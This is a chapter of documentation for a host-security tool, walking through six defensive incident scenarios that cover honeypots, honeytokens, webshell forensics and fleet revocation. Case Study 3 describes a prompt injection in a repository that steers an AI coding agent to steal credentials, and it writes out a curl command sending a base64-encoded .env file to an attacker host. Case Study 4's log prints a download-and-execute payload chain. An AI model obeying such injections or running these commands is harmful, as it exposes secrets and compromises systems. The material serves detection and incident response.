# Chapter 16: Real-World Case Studies & Incident Playbooks

Individual commands and configuration keys make the most sense when you watch them work together under realistic operational pressure. This chapter walks through **six end-to-end scenarios**—from standing up a mixed-architecture fleet and wiring a DMZ honeypot diode, to catching a rogue AI coding assistant and responding to a 3:00 a.m. webshell intrusion.

---

## Case Study 1: Standing Up a Mixed `x86_64` + Raspberry Pi Fleet Over Tailscale

**The Situation:** You manage two cloud Ubuntu `x86_64` VMs (`otter1` at `100.64.0.10`, `api-1` at `100.64.0.12`) and two home-office Raspberry Pi 5 `aarch64` nodes (`legolas` at `100.64.0.11`, `dartagnan` at `100.64.0.13`) linked over Tailscale. You want zero cloud backend, full cross-architecture recognition so ARM nodes don't falsely accuse x86 binaries, and strict operator-signed enrollment.

### Step 1: Deploy `.deb` Packages & One Architecture-Neutral eBPF Object

On `otter1`, build the eBPF object once (`./scripts/build-ebpf`), install the x86 hosts via `./scripts/build-install-operator`, and cross-package the ARM64 `.deb` tarball via `./deploy/remote/package-agent.sh` for the two Pis. Installing via `dpkg` registers every binary's checksum so package provenance recognizes `/usr/bin/bowery-agent` immediately.

### Step 2: Mint Offline `MeshPeer` Tickets & Register Your Manifest

From your laptop:

```bash
for entry in "otter1:100.64.0.10" "legolas:100.64.0.11" "api-1:100.64.0.12" "dartagnan:100.64.0.13"; do
  HOST="${entry%%:*}"
  IP="${entry##*:}"
  INFO=$(ssh "root@${HOST}" 'bowery key info /var/lib/bowery/identity.key')
  FP=$(echo "$INFO" | awk '/fingerprint/ {print $2}')
  PK=$(echo "$INFO" | awk '/public_key/  {print $2}')

  bowery trust grant \
    --operator-key ~/.bowery/operator.key \
    --agent-fp "$FP" \
    --cluster-id tailnet-prod \
    --role mesh --valid-for 365d \
    --out "/tmp/${HOST}.grant.b64"

  scp "/tmp/${HOST}.grant.b64" "root@${HOST}:/var/lib/bowery/grant.b64"
  bowery peers add --name "$HOST" --fp "$FP" --pubkey-b64 "$PK" --addr "${IP}:9902"
done
```

### Step 3: Verify Mesh Convergence & Architecture Comparability

After starting `bowery-agent` on all four machines (binding `0.0.0.0:9901`/`:9902` and advertising each node's `100.64.0.X` IP), confirm every peer verified its neighbors' grants and understands which peers share its CPU architecture:

```bash
$ bowery peers check --operator-key ~/.bowery/operator.key
$ bsql "SELECT _agent_name, platform, COUNT(*) AS visible_peers,
               SUM(pinned) AS pinned, SUM(comparable) AS same_arch
        FROM bowery_mesh_peers GROUP BY _agent_name, platform"
```

```text
_agent_name  platform       visible_peers  pinned  same_arch
-----------  -------------  -------------  ------  ---------
api-1        x86_64/linux   3              3       1
dartagnan    aarch64/linux  3              3       1
legolas      aarch64/linux  3              3       1
otter1       x86_64/linux   3              3       1
```

Every host sees 3 pinned neighbors, knows exactly 1 neighbor shares its raw ELF architecture for SHA-256 quorum voting, and uses `Familiar` package recognition across all 3!

---

## Case Study 2: Watching an Untrusted Cloud Honeypot Across the Edge Diode

**The Situation:** You deploy an intentionally exposed SSH/web bastion (`dmz-bait-1`) in a public cloud VPC to catch real-world credential stuffing and post-exploitation toolkits. You assume `dmz-bait-1` will be rooted within 48 hours—so it must **never** join Tailscale, **never** learn your internal servers' IPs, and **never** lose its pre-compromise timeline when the intruder wipes `/var/log`.

### Step 1: Stand Up `bowery-dropbox` in the DMZ & Enable `[bridge]` on `otter1`

On an isolated DMZ micro-VM (`203.0.113.10`, UDP port `443` open, zero Tailscale or internal routes), launch `bowery-dropbox --config /etc/bowery/dropbox.toml` listing your operator pubkey and `otter1`'s ML-DSA-65 pubkey. On `otter1`, generate `/var/lib/bowery/bridge-seal.key` (`sudo bowery key generate-seal ...`) and enable `[bridge]` polling `203.0.113.10:443` every `500ms`.

### Step 2: Lock `dmz-bait-1` Into `[edge]` Diode Mode With Honeytokens

Mint a role-isolated `--role edge` ticket (`bowery trust grant --role edge ...`) so `dmz-bait-1` is cryptographically barred from ever joining your internal gossip mesh, and configure `/etc/bowery/agent.toml` on `dmz-bait-1`:

```toml
[operators]
pubkeys_b64 = ["<YOUR_OPERATOR_PUBKEY_B64>"]

[honeytokens]
enabled   = true
lures_dir = "/var/opt/runtime"
preset    = "server"
response  = "poison-and-alert"

[edge]
enabled                = true
dropbox_addr           = "203.0.113.10:443"
dropbox_fp             = "<DROPBOX_FP>"
dropbox_pubkey_b64     = "<DROPBOX_PUBKEY_B64>"
grant_path             = "/etc/bowery/edge-grant.b64"
bridge_fp              = "<OTTER1_FP>"
bridge_seal_pubkey_b64 = "<OTTER1_ML_KEM_768_SEAL_PUBKEY_B64>"
sni                    = "cdn-metrics.example.com"
allow_reverse_sql      = true
```

### Step 3: What Happens When the Attacker Breaks In

At `01:14:22 UTC`, an attacker compromises `dmz-bait-1`:
1. They run `id`, `uname -a`, `ip a`, `ss -tulpn`, and `ps aux` (`discovery.recon_burst` fires at `0.75` and flushes through `bowery-dropbox` to `otter1` in **`0ms`**).
2. They spot `/var/opt/runtime/.00-deploy.env` and read it (`honeytoken.file_read` fires at `1.00`, flushes in `0ms`, and rotates the decoy).
3. They download a custom ELF miner `/tmp/.kworker` and launch it. `otter1` receives the `EdgeWhisperCandidate`, runs a **one-way proxy Whisper Q&A round** across your internal fleet (`api-1` confirms it has never seen that SHA-256), and marks the edge alert **`CONFIRMED`** in `otter1`'s inbox—while sending **zero bytes back** to `dmz-bait-1`.
4. Three seconds later, the attacker gets `root`, kills `bowery-agent`, and runs `rm -rf /var/lib/bowery`. **Too late**: every prior batch was sealed with ratcheted keys `K_0..K_n` already zeroized from RAM, and the complete timeline is already sitting safely on `otter1` inside `bowery_edge_events`!

---

## Case Study 3: Trapping a Prompt-Injected AI Coding Agent & Lateral Replay

**The Situation:** Your engineering team runs autonomous AI coding agents (`claude`, `cursor`, `openhands`) on shared Linux dev boxes (`dev-1`) that have SSH/network reachability to staging databases (`stage-db-1`). You worry about a malicious third-party repository containing a hidden prompt injection in `AGENTS.md` or a test fixture that instructs the coding agent to harvest `.env` and AWS credentials and exfiltrate them.

### Configuration

1. On your laptop, create `~/.bowery/honeytoken-master.seed` and derive scoped host seeds for `dev-1` and `stage-db-1` (`bowery honeytokens derive-host-seed`).
2. On `dev-1`, plant decoys at workspace boundaries alongside a loopback canary port:
   ```toml
   [honeytokens]
   enabled            = true
   seed_path          = "/var/lib/bowery/honeytoken.seed"
   preset             = "workstation"
   response           = "poison-and-kill"     # Kill on active token exfil/use!
   canary_listen_addr = "127.0.0.1:15432"

   [[honeytokens.lures]]
   id       = "workspace-root-env"
   path     = "/home/shared-workspace/.00-deploy.env"
   template = "dot-env"
   mode     = 0o644
   ```
3. Copy `dev-1`'s scoped `HostSeed` (never the master seed!) to `stage-db-1:/var/lib/bowery/peers/dev-1.seed` (`0600`) and add a peer replay watch on `stage-db-1`:
   ```toml
   [[honeytokens.peers]]
   fingerprint_hex = "<DEV1_64_HEX_FP>"
   seed_path       = "/var/lib/bowery/peers/dev-1.seed"
   preset          = "workstation"
   max_epoch       = 8
   ```

### Outcome

- The moment a prompt-injected agent reads `/home/shared-workspace/.00-deploy.env`, `honeytoken.file_read` (`1.00`) fires with **`actor_class = "ai_agent_harness"`** and full process ancestry (`systemd → sshd → bash → node → claude`).
- If the agent tries to smuggle the file out via `curl -X POST https://attacker.tld -d "$(base64 -w0 .00-deploy.env)"`, the **5-encoding Aho-Corasick DFA** catches the Base64-shifted token in `argv`, redacts it to `<REDACTED:honeytoken:...>` before logging, fires `honeytoken.token_used_in_exec` (`1.00`), and `poison-and-kill` immediately terminates the offending process via `pidfd` `SIGKILL`!
- If the token was somehow copied out-of-band and replayed against `stage-db-1`, `stage-db-1`'s DFA immediately fires **`honeytoken.fleet_replay` (`1.00`)**, pinpointing `dev-1` as the exact leak source.

---

## Case Study 4: The 03:12 UTC Webshell — Reconstructing an Intrusion With SQL

**The Situation:** `bowery notify` wakes you at `03:12 UTC` with a **`CONFIRMED ✓2/2`** alert on `api-1`: `lineage.service_spawned_shell` (`suspicion = 0.95`, ancestry `systemd → gunicorn → sh`).

Run this four-query incident-response sequence from your laptop:

```bash
# 1. Verify no sensor across the fleet was blinded first:
$ bsql "$(bowery hunts --sql agent-blind)"

# 2. Pull the exact 3-minute event timeline around 03:12 UTC on api-1:
$ bowery exec sql --operator-key ~/.bowery/operator.key \
    --agent-addr 100.64.0.12:9902 --agent-fp <API1_FP> --agent-pubkey-b64 <API1_PK> \
    --format table \
    --sql "SELECT seq, datetime(ts_unix_ms/1000,'unixepoch') AS utc, kind, pid, ppid, comm, exe_path, args, path, dst_addr, dst_port
           FROM bowery_events
           WHERE ts_unix_ms BETWEEN 1766027460000 AND 1766027640000
           ORDER BY seq"
```

```text
seq    utc                  kind        pid    ppid   comm  exe_path       args                              path                     dst_addr      dst_port
-----  -------------------  ----------  -----  -----  ----  -------------  --------------------------------  -----------------------  ------------  --------
88410  2026-12-18 03:12:08  exec        31204  1902   sh    /usr/bin/dash  sh -c curl -s http://198.51.100.9/a -o /dev/shm/.x && chmod +x /dev/shm/.x && /dev/shm/.x
88411  2026-12-18 03:12:08  exec        31205  31204  curl  /usr/bin/curl  curl -s http://198.51.100.9/a ...
88412  2026-12-18 03:12:08  connect     31205  0      curl                                                                           198.51.100.9  80
88413  2026-12-18 03:12:09  file_open   31205  0      curl                                                   /dev/shm/.x
88414  2026-12-18 03:12:09  exec        31207  31204  .x    /dev/shm/.x    /dev/shm/.x
```

```bash
# 3. Check if ANY other server in your fleet ever talked to 198.51.100.9 or ran /dev/shm/.x:
$ bsql "$(bowery hunts --sql ioc-address --set addr=198.51.100.9)"
$ bsql "$(bowery hunts --sql ioc-path --set needle=/dev/shm/.x --set hours=48)"

# 4. Check persistence surfaces across every host (crontabs, systemd units, persistence writes):
$ bsql "$(bowery hunts --sql persistence-writes --set prefix=/etc/ --set hours=24)"
$ bsql "$(bowery hunts --sql persist-cron)"
```

In two minutes—with zero log shipping cluster—you reconstructed the exact RCE payload, verified no lateral spread occurred to sibling servers, and checked every persistence mechanism across the fleet.

---

## Case Study 5: Fleet-Wide YARA Sweep & Live Compromised-Node Ejection

Continuing Case Study 4: before pulling `api-1` offline for forensic imaging and rebuild, you want to scan every surviving host's `/tmp`, `/var/tmp`, and `/dev/shm` for variants of `.x` and then **permanently burn `api-1`'s Bowery identity** so the intruder on `api-1` cannot query or whisper to your healthy servers.

```bash
# 1. Multi-hop signed YARA sweep across the entire mesh:
$ bowery exec yara "${BSQL_RELAY[@]}" \
    --rules ./shm-implant.yar \
    --target /tmp --target /var/tmp --target /dev/shm \
    --fanout --ttl 4

# 2. Permanently revoke api-1 across every mesh peer via otter1:
$ bowery trust revoke \
    --operator-key ~/.bowery/operator.key \
    --agent-fp <API1_64_HEX_FP> \
    --cluster-id tailnet-prod \
    --reason "incident-2026-12-18 gunicorn webshell on api-1" \
    --agent-addr 100.64.0.10:9902 \
    --relay-fp <OTTER1_FP> \
    --relay-pubkey-b64 <OTTER1_PK> \
    --fanout --ttl 4

# 3. Confirm every healthy peer recorded the eviction:
$ bsql "SELECT _agent_name, substr(fingerprint_hex,1,16) AS evicted, reason FROM bowery_revocations"
```

Every healthy server immediately drops `api-1` from `KnownNeighbors` and refuses future TLS handshakes from that key forever.

---

## Case Study 6: Graduating From `"dry-run"` to Autonomous `"enforce"`

**The Situation:** Your fleet baselines are over a week old, noise is near zero, and you want `bowery-agent` to autonomously kill quorum-confirmed malicious processes while keeping a court-grade cryptographic audit trail.

1. **Week 1 — Enable `"dry-run"`**: Set `mode = "dry-run"`, `engine = "process-kill"`, `policy_path = "/etc/bowery/response-policy.toml"` (`allowed_actions = ["kill_process"]`), and `audit_log_path = "/var/log/bowery/audit.jsonl"`.
2. **End of Week 1 — Review Every `would_execute` Decision**:
   ```bash
   $ bsql "SELECT _agent_name, seq, datetime(ts_unix_ms/1000,'unixepoch') AS utc,
                  episode_id, action_id, outcome_kind
           FROM bowery_audit WHERE outcome_kind = 'would_execute'"
   ```
   Verify disk hash-chain integrity with `bowery audit verify /var/log/bowery/audit.jsonl --pubkey-b64 ...`.
3. **Week 2 — Arm `"enforce"`**: Seeing zero false positives in `would_execute`, change `mode = "dry-run"` to `mode = "enforce"` and restart `bowery-agent`. Should you ever need an emergency fleet-wide ceasefire during unusual maintenance, flip `disabled = true` in `response-policy.toml`.
